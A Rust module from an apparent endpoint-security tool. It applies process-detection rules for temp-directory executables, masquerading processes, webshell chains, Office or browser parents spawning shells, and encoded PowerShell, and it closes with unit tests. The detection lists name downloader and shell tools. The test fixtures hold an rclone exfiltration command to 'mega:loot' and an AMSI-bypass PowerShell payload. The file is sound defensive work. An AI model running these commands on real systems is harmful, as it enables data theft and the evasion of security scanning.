//! 进程规则 / Process rules

use std::collections::HashMap;

use crate::engine::respond::policy::Action;
use crate::util::text::truncate;
use crate::domain::*;
use crate::engine::state::Shared;

use super::engine::{
    dedup_bucket, mark, process_dedup_id, push_alert, push_alert_with_attack,
};
use super::rules_command;
use crate::engine::sensors::watch::benign;

pub(super) fn detect_processes(
    s: &mut Shared,
    actions: &mut Vec<Action>,
    snap: &Snapshot,
    by_pid: &HashMap<u32, &ProcInfo>,
) {
    for p in &snap.procs {
        detect_one(s, actions, p, by_pid);
    }
}

/// 对单个进程执行全部进程规则（快照轮询与实时进程启动事件共用）
pub(super) fn detect_one(s: &mut Shared, actions: &mut Vec<Action>, p: &ProcInfo, by_pid: &HashMap<u32, &ProcInfo>) {
    let name = p.name.to_ascii_lowercase();
    let exe_raw = p.executable_path.as_deref().unwrap_or_default();
    let exe = exe_raw.to_ascii_lowercase();
    let raw_cmd = p.command_line.clone().unwrap_or_default();
    let raw_cmd_l = raw_cmd.to_ascii_lowercase();
    // PowerShell 编码载荷先还原：规则看「原命令 + 明文脚本」，告警详情先给明文
    let (cmd, cmd_l) = match super::ps_decode::decode_encoded_command(&raw_cmd) {
        Some(script) => {
            let cmd = format!("[已解码 -EncodedCommand] {} | 原始命令: {}", script, raw_cmd);
            let cmd_l = cmd.to_ascii_lowercase();
            (cmd, cmd_l)
        }
        None => (raw_cmd, raw_cmd_l.clone()),
    };
    // Shell 的 heredoc 正文是喂给子程序的数据：剔除后再匹配，子程序执行的内容另作为独立进程判定
    let (cmd, cmd_l) = match super::heredoc::is_shell(&name).then(|| super::heredoc::strip(&cmd)).flatten() {
        Some(stripped) => {
            let lower = stripped.to_ascii_lowercase();
            (stripped, lower)
        }
        None => (cmd, cmd_l),
    };

    let in_temp = exe.contains("\\temp\\")
        || exe.starts_with("/tmp/")
        || exe.starts_with("/private/tmp/")
        || exe.starts_with("/var/tmp/");
    // 安装 / 更新器会正常从 Temp 运行、创建服务与启动项，仅降级不直接判定恶意
    let parent_name = by_pid
        .get(&p.parent_process_id)
        .map(|x| x.name.to_ascii_lowercase())
        .unwrap_or_default();
    let installer = crate::engine::sensors::watch::benign::is_installer_process(&name, &raw_cmd_l)
        || crate::engine::sensors::watch::benign::is_installer_process(&parent_name, "");
    // 向上收集父链，用于识别终端 / IDE 启动的开发构建产物与 IIS 执行链
    let mut ancestors: Vec<String> = Vec::new();
    let mut cur = p.parent_process_id;
    for _ in 0..6 {
        if cur == 0 || cur == p.process_id {
            break;
        }
        match by_pid.get(&cur) {
            Some(pp) => {
                ancestors.push(pp.name.to_ascii_lowercase());
                cur = pp.parent_process_id;
            }
            None => break,
        }
    }
    let from_dev_shell = ancestors.iter().any(|n| {
        matches!(
            n.as_str(),
            "terminal"
                | "iterm"
                | "iterm2"
                | "code"
                | "cursor"
                | "windsurf"
                | "trae"
                | "trae cn"
                | "zed"
                | "xcode"
                | "idea"
                | "pycharm"
                | "goland"
                | "clion"
                | "alacritty"
                | "kitty"
                | "warp"
                | "tmux"
        )
    });
    let platform_process = benign::is_platform_process(&name, &exe);
    let build_artifact = benign::is_dev_build_artifact(&exe, &ancestors);
    let bucket = dedup_bucket();
    let proc_key = process_dedup_id(&name, &exe);

    // 0) 威胁情报恶意哈希：命中订阅 IOC 或在线信誉缓存中的恶意哈希
    let intel_hit = if s.settings.intel_enabled && !s.intel.sha256.is_empty() {
        p.executable_path.as_deref().and_then(|path| {
            let hash = crate::services::intel::file_sha256_cached_or_queue(path)?;
            s.intel.is_bad_hash(&hash).map(|reason| (hash, reason))
        })
    } else {
        None
    };
    if let Some((hash, reason)) = intel_hit {
        push_alert(
            s,
            actions,
            Severity::Critical,
            "进程",
            "进程命中威胁情报恶意哈希",
            &format!(
                "PID {} | {} | sha256={} | {}",
                p.process_id,
                truncate(exe_raw, 180),
                truncate(&hash, 16),
                reason
            ),
            Some(p.process_id),
            None,
            format!("intel:hash:{}:{}", p.process_id, hash),
        );
        mark(s, p.process_id, "威胁情报恶意哈希");
    }

    // 0.1) 命令行命中情报域名 / URL / IP（如 curl 拉取恶意载荷地址）
    let cmd_intel_hit = if s.settings.intel_enabled && !cmd.is_empty() {
        s.intel.match_text(&cmd)
    } else {
        None
    };
    if let Some(reason) = cmd_intel_hit {
        push_alert(
            s,
            actions,
            Severity::Critical,
            "进程",
            "命令行命中威胁情报",
            &format!(
                "PID {} | {} | {} | {}",
                p.process_id,
                truncate(exe_raw, 120),
                reason,
                truncate(&cmd, 180)
            ),
            Some(p.process_id),
            None,
            format!("intel:cmd:{}:{}", p.process_id, truncate(&reason, 80)),
        );
        mark(s, p.process_id, "命令行命中威胁情报");
    }

    // 1) 伪装成 Chrome 组件的可疑进程（Temp 目录下的 chrome-*）
    if name == "chrome-helper.exe" || (name.starts_with("chrome-") && in_temp) {
        push_alert(
            s,
            actions,
            Severity::Critical,
            "进程",
            "伪装 Chrome 后门进程",
            &proc_detail(p.process_id, exe_raw, &cmd, 200),
            Some(p.process_id),
            None,
            format!("proc:fakechrome:{}:{}", proc_key, bucket),
        );
        mark(s, p.process_id, "伪装 Chrome 后门");
    }

    // 2) 临时目录/伪装目录可执行文件
    if exe.ends_with(".exe") && exe.contains("\\windows\\temp\\") && !installer {
        push_alert(
            s,
            actions,
            Severity::High,
            "进程",
            "Windows\\Temp 目录可执行文件运行",
            &proc_detail(p.process_id, exe_raw, &cmd, 180),
            Some(p.process_id),
            None,
            format!("proc:temp:{}:{}", proc_key, bucket),
        );
        mark(s, p.process_id, "Temp 目录可执行");
    }
    if exe.ends_with(".exe") && exe.contains("\\appdata\\local\\temp\\") && !installer {
        push_alert(
            s,
            actions,
            Severity::High,
            "进程",
            "AppData\\Temp 目录可执行文件运行",
            &proc_detail(p.process_id, exe_raw, &cmd, 180),
            Some(p.process_id),
            None,
            format!("proc:apptemp:{}:{}", proc_key, bucket),
        );
        mark(s, p.process_id, "AppData Temp 可执行");
    }
    if exe.contains("\\programdata\\syshealth") {
        push_alert(
            s,
            actions,
            Severity::Critical,
            "进程",
            "SysHealth 伪装目录执行",
            &proc_detail(p.process_id, exe_raw, &cmd, 180),
            Some(p.process_id),
            None,
            format!("proc:devhealth:{}:{}", proc_key, bucket),
        );
        mark(s, p.process_id, "SysHealth 伪装目录");
    }

    // 2.5) macOS 可疑执行目录：/tmp、/private/tmp、/var/tmp、/Users/Shared、用户 Caches
    // Caches 下的 .app 应用更新器（如 Sparkle updater）属于正常行为，排除以降低误报
    let mac_tmp = exe.starts_with("/tmp/")
        || exe.starts_with("/private/tmp/")
        || exe.starts_with("/var/tmp/")
        || exe.starts_with("/users/shared/");
    let mac_caches = exe.contains("/library/caches/") && !exe.contains(".app/contents/macos/");
    if !exe.is_empty()
        && (mac_tmp || mac_caches)
        && !installer
        && !from_dev_shell
        && !platform_process
        && !build_artifact
    {
        push_alert(
            s,
            actions,
            Severity::High,
            "进程",
            "macOS 临时/共享目录可执行文件运行",
            &proc_detail(p.process_id, exe_raw, &cmd, 180),
            Some(p.process_id),
            None,
            format!("proc:mactemp:{}:{}", proc_key, bucket),
        );
        mark(s, p.process_id, "macOS 临时目录可执行");
    }

    // 2.6) 系统进程伪装：Windows 名字直接看路径；macOS 的名字很普通（finder、cron、dock），
    // 终端里跑的自建工具与构建产物放过，并且要用内核给出的真实路径（ps 的路径是可伪造的 argv[0]）
    let masq = if name.ends_with(".exe") {
        super::masquerade::judge(&name, &exe)
    } else if super::masquerade::needs_real_path(&name) && !from_dev_shell && !build_artifact {
        let real = crate::platform::process_identity(p.process_id).map(|(_, path)| path).unwrap_or_else(|| exe_raw.to_string());
        super::masquerade::judge(&name, &real.to_ascii_lowercase())
    } else {
        None
    };
    if let Some((sev, why)) = masq {
        push_alert_with_attack(
            s,
            actions,
            sev,
            "进程",
            "系统进程伪装",
            &format!("{} | {}", proc_detail(p.process_id, exe_raw, &cmd, 160), why),
            Some(p.process_id),
            None,
            format!("proc:masq:{}:{}", proc_key, bucket),
            super::masquerade::attack(),
        );
        mark(s, p.process_id, "系统进程伪装");
    }

    // 3) IIS 应用池 → MSBuild 异常执行链（WebShell 特征）
    if name == "msbuild.exe" {
        let from_iis = ancestors.iter().any(|n| n == "w3wp.exe");
        let bad_cmd =
            exe.contains("\\temp\\") || cmd_l.contains("syshealth") || cmd_l.contains("programdata");
        if from_iis || bad_cmd {
            let sev = if from_iis || cmd_l.contains("syshealth") {
                Severity::Critical
            } else {
                Severity::High
            };
            push_alert(
                s,
                actions,
                sev,
                "进程",
                "IIS / MSBuild 异常执行链（WebShell 特征）",
                &format!(
                    "PID {} 父链 {:?} | {}",
                    p.process_id,
                    ancestors,
                    truncate(&cmd, 150)
                ),
                Some(p.process_id),
                None,
                format!("proc:msbuild:{}:{}", proc_key, bucket),
            );
            mark(s, p.process_id, "IIS→MSBuild 异常链");
        }
    }

    // 3.5) Office / 浏览器异常启动 Shell 或下载器（进程血缘检测）
    let parent_is_doc = matches!(
        parent_name.as_str(),
        "winword.exe"
            | "excel.exe"
            | "powerpnt.exe"
            | "outlook.exe"
            | "acrord32.exe"
            | "microsoft word"
            | "microsoft excel"
            | "microsoft powerpoint"
            | "pages"
            | "numbers"
            | "keynote"
    );
    let parent_is_browser = matches!(
        parent_name.as_str(),
        "chrome"
            | "google chrome"
            | "firefox"
            | "safari"
            | "msedge"
            | "brave"
            | "arc"
            | "opera"
            | "vivaldi"
    );
    let child_is_shell_or_downloader = matches!(
        name.as_str(),
        "sh"
            | "bash"
            | "zsh"
            | "osascript"
            | "curl"
            | "wget"
            | "python"
            | "python3"
            | "powershell.exe"
            | "powershell"
            | "cmd.exe"
            | "wscript.exe"
            | "cscript.exe"
            | "mshta.exe"
            | "certutil.exe"
            | "bitsadmin.exe"
    );
    if (parent_is_doc || parent_is_browser) && child_is_shell_or_downloader {
        push_alert_with_attack(
            s,
            actions,
            Severity::High,
            "进程",
            "Office / 浏览器异常启动 Shell 或下载器",
            &format!(
                "PID {} 父进程 {} | {} | {}",
                p.process_id,
                parent_name,
                truncate(exe_raw, 140),
                truncate(&cmd, 160)
            ),
            Some(p.process_id),
            None,
            format!("proc:lineage:{}:{}:{}", parent_name, proc_key, bucket),
            vec!["T1204.002".into(), "T1059".into()],
        );
        mark(s, p.process_id, "文档/浏览器→Shell 异常链");
    }

    // 3.6) 数据库 / 中间件进程拉起 Shell（xp_cmdshell、webshell、Log4Shell、Redis 未授权）
    let parent_cmd_l = by_pid
        .get(&p.parent_process_id)
        .and_then(|x| x.command_line.as_deref())
        .unwrap_or_default()
        .to_ascii_lowercase();
    if let Some(h) = super::server_exploit::judge(&parent_name, &parent_cmd_l, &name, &cmd_l) {
        push_alert_with_attack(
            s,
            actions,
            h.severity,
            "入侵",
            &super::server_exploit::title(h.server),
            &format!("父进程 {} (PID {}) → {}", parent_name, p.parent_process_id, proc_detail(p.process_id, exe_raw, &cmd, 180)),
            Some(p.process_id),
            None,
            format!("proc:server-shell:{}:{}:{}", h.server, proc_key, bucket),
            super::server_exploit::attack(h.server),
        );
        mark(s, p.process_id, "服务端进程拉起 Shell");
    }

    // 3.7) 「运行」框粘贴执行的下载器（ClickFix / 假验证码）
    if let Some(h) = super::lolbin::clickfix(&parent_name, &name, &cmd_l) {
        push_alert_with_attack(
            s,
            actions,
            h.severity,
            "入侵",
            h.title,
            &format!("父进程 {} → {}", parent_name, proc_detail(p.process_id, exe_raw, &cmd, 200)),
            Some(p.process_id),
            None,
            format!("proc:clickfix:{}:{}", proc_key, bucket),
            h.attack.iter().map(|t| t.to_string()).collect(),
        );
        mark(s, p.process_id, h.title);
    }

    // 4) 命令行特征规则与组合条件
    rules_command::detect_command_rules(s, actions, p, &name, &cmd, &cmd_l, installer);
}

/// 告警详情「PID | 程序 | 参数」：命令行通常以程序路径开头，只保留路径之后的参数，避免同一路径写两遍
fn proc_detail(pid: u32, exe: &str, cmd: &str, limit: usize) -> String {
    let trimmed = cmd.trim();
    let args = strip_program(trimmed, exe).unwrap_or(trimmed);
    if args.is_empty() {
        format!("PID {} | {}", pid, exe)
    } else {
        format!("PID {} | {} | {}", pid, exe, truncate(args, limit))
    }
}

fn strip_program<'a>(cmd: &'a str, exe: &str) -> Option<&'a str> {
    if exe.is_empty() {
        return None;
    }
    let quoted = format!("\"{}\"", exe);
    for prefix in [quoted.as_str(), exe] {
        if cmd.len() >= prefix.len()
            && cmd.is_char_boundary(prefix.len())
            && cmd[..prefix.len()].eq_ignore_ascii_case(prefix)
        {
            let rest = &cmd[prefix.len()..];
            if rest.is_empty() || rest.starts_with(char::is_whitespace) {
                return Some(rest.trim_start());
            }
        }
    }
    None
}

#[cfg(test)]
mod tests {

    #[test]
    fn proc_detail_drops_repeated_program_path() {
        let d = super::proc_detail(7, "/private/tmp/x/gs", "/private/tmp/x/gs -config cfg.yaml", 180);
        assert_eq!(d, "PID 7 | /private/tmp/x/gs | -config cfg.yaml");
        let d = super::proc_detail(7, "c:\\temp\\a.exe", "\"C:\\Temp\\a.exe\" /s", 180);
        assert_eq!(d, "PID 7 | c:\\temp\\a.exe | /s");
        assert_eq!(super::proc_detail(7, "/tmp/a", "/tmp/a", 180), "PID 7 | /tmp/a");
        // 命令行不以程序路径开头时原样保留
        assert_eq!(super::proc_detail(7, "/tmp/a", "sh -c x", 180), "PID 7 | /tmp/a | sh -c x");
        // 路径只是前缀的一部分时不截
        assert_eq!(super::proc_detail(7, "/tmp/a", "/tmp/ab -x", 180), "PID 7 | /tmp/a | /tmp/ab -x");
    }
    use super::*;
    use crate::engine::respond::policy::Action;
    use crate::domain::{ProcInfo, Snapshot};
    use crate::engine::state::Shared;

    fn proc(pid: u32, ppid: u32, name: &str, exe: &str) -> ProcInfo {
        ProcInfo {
            process_id: pid,
            parent_process_id: ppid,
            name: name.into(),
            executable_path: Some(exe.into()),
            command_line: Some(exe.into()),
        }
    }

    #[test]
    fn skips_go_build_cache_and_ide_launched_tmp_binary() {
        let mut shared = Shared::new(true);
        shared.settings.shield_enabled = true;
        shared.alerts.clear();
        let snap = Snapshot {
            procs: vec![
                proc(10, 1, "go", "/usr/local/go/bin/go"),
                proc(
                    11,
                    10,
                    "go-stress",
                    "/Users/a/Library/Caches/go-build/f4/f4d0e7b0d1b2612d07f719928b87d44e4d0c9e0e4176e14e175b1e00cefea5bf-d/go-stress",
                ),
                proc(20, 1, "Trae CN", "/Applications/Trae CN.app/Contents/MacOS/Trae CN"),
                proc(21, 20, "zsh", "/bin/zsh"),
                proc(22, 21, "go-stress-local", "/tmp/go-stress-local"),
            ],
            ..Default::default()
        };
        let mut by_pid: HashMap<u32, &ProcInfo> = HashMap::new();
        for p in &snap.procs {
            by_pid.insert(p.process_id, p);
        }
        let mut actions: Vec<Action> = Vec::new();
        detect_processes(&mut shared, &mut actions, &snap, &by_pid);
        assert!(
            shared.alerts.is_empty(),
            "构建缓存与 IDE 启动的临时二进制不应告警: {:?}",
            shared.alerts.iter().map(|a| a.title.clone()).collect::<Vec<_>>()
        );
    }

    #[test]
    fn detects_office_spawning_shell_child() {
        let mut shared = Shared::new(true);
        shared.settings.shield_enabled = true;
        shared.alerts.clear();
        let mut doc = proc(30, 1, "winword.exe", r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE");
        doc.command_line = Some("WINWORD.EXE".into());
        let mut child = proc(31, 30, "cmd.exe", r"C:\Windows\System32\cmd.exe");
        child.command_line = Some("cmd.exe /c powershell -enc AAAA".into());
        let snap = Snapshot {
            procs: vec![doc, child],
            ..Default::default()
        };
        let mut by_pid: HashMap<u32, &ProcInfo> = HashMap::new();
        for p in &snap.procs {
            by_pid.insert(p.process_id, p);
        }
        let mut actions: Vec<Action> = Vec::new();
        detect_processes(&mut shared, &mut actions, &snap, &by_pid);
        assert!(shared
            .alerts
            .iter()
            .any(|a| a.title == "Office / 浏览器异常启动 Shell 或下载器"));
    }
    /// 真实误报回归：Shell 命令里 heredoc 正文提到 rclone 与 mega（编辑测试代码），不应判成外传；
    /// 同样的字样真正作为命令执行时照报
    #[test]
    fn heredoc_text_is_not_a_command() {
        let run = |name: &str, exe: &str, cmd: &str| {
            let mut shared = Shared::new(true);
            shared.settings.shield_enabled = true;
            shared.alerts.clear();
            let mut p = proc(50, 1, name, exe);
            p.command_line = Some(cmd.into());
            let snap = Snapshot { procs: vec![p], ..Default::default() };
            let by_pid: HashMap<u32, &ProcInfo> = snap.procs.iter().map(|p| (p.process_id, p)).collect();
            let mut actions: Vec<Action> = Vec::new();
            detect_processes(&mut shared, &mut actions, &snap, &by_pid);
            shared.alerts.iter().map(|a| a.title.clone()).collect::<Vec<_>>()
        };
        let edit = r#"/bin/zsh -c source /x.sh 2>/dev/null || true && eval 'cd /w; python3 - <<'"'"'EOF'"'"'\012s=s.replace("rclone.exe copy C:\\Finance mega:loot --transfers 32")\012EOF\012cargo test -q --lib' < /dev/null"#;
        let alerts = run("zsh", "/bin/zsh", edit);
        assert!(!alerts.iter().any(|t| t.contains("MEGA")), "{alerts:?}");
        let real = run("zsh", "/bin/zsh", "/bin/zsh -c rclone copy ~/Documents mega:loot --transfers 32");
        assert!(real.iter().any(|t| t.contains("MEGA")), "{real:?}");
    }

    #[test]
    fn encoded_powershell_is_decoded_before_rules() {
        use base64::Engine;
        let mut shared = Shared::new(true);
        shared.settings.shield_enabled = true;
        shared.alerts.clear();
        let script = "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)";
        let bytes: Vec<u8> = script.encode_utf16().flat_map(|u| u.to_le_bytes()).collect();
        let payload = base64::engine::general_purpose::STANDARD.encode(bytes);
        let mut ps = proc(40, 1, "powershell.exe", r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe");
        ps.command_line = Some(format!("powershell.exe -NoP -W Hidden -e {payload}"));
        let snap = Snapshot { procs: vec![ps], ..Default::default() };
        let mut by_pid: HashMap<u32, &ProcInfo> = HashMap::new();
        for p in &snap.procs {
            by_pid.insert(p.process_id, p);
        }
        let mut actions: Vec<Action> = Vec::new();
        detect_processes(&mut shared, &mut actions, &snap, &by_pid);
        let hit = shared
            .alerts
            .iter()
            .find(|a| a.title.contains("AMSI 绕过"))
            .unwrap_or_else(|| panic!("{:?}", shared.alerts.iter().map(|a| a.title.clone()).collect::<Vec<_>>()));
        assert!(hit.detail.contains("已解码") && hit.detail.contains("AmsiUtils"), "{}", hit.detail);
    }
}
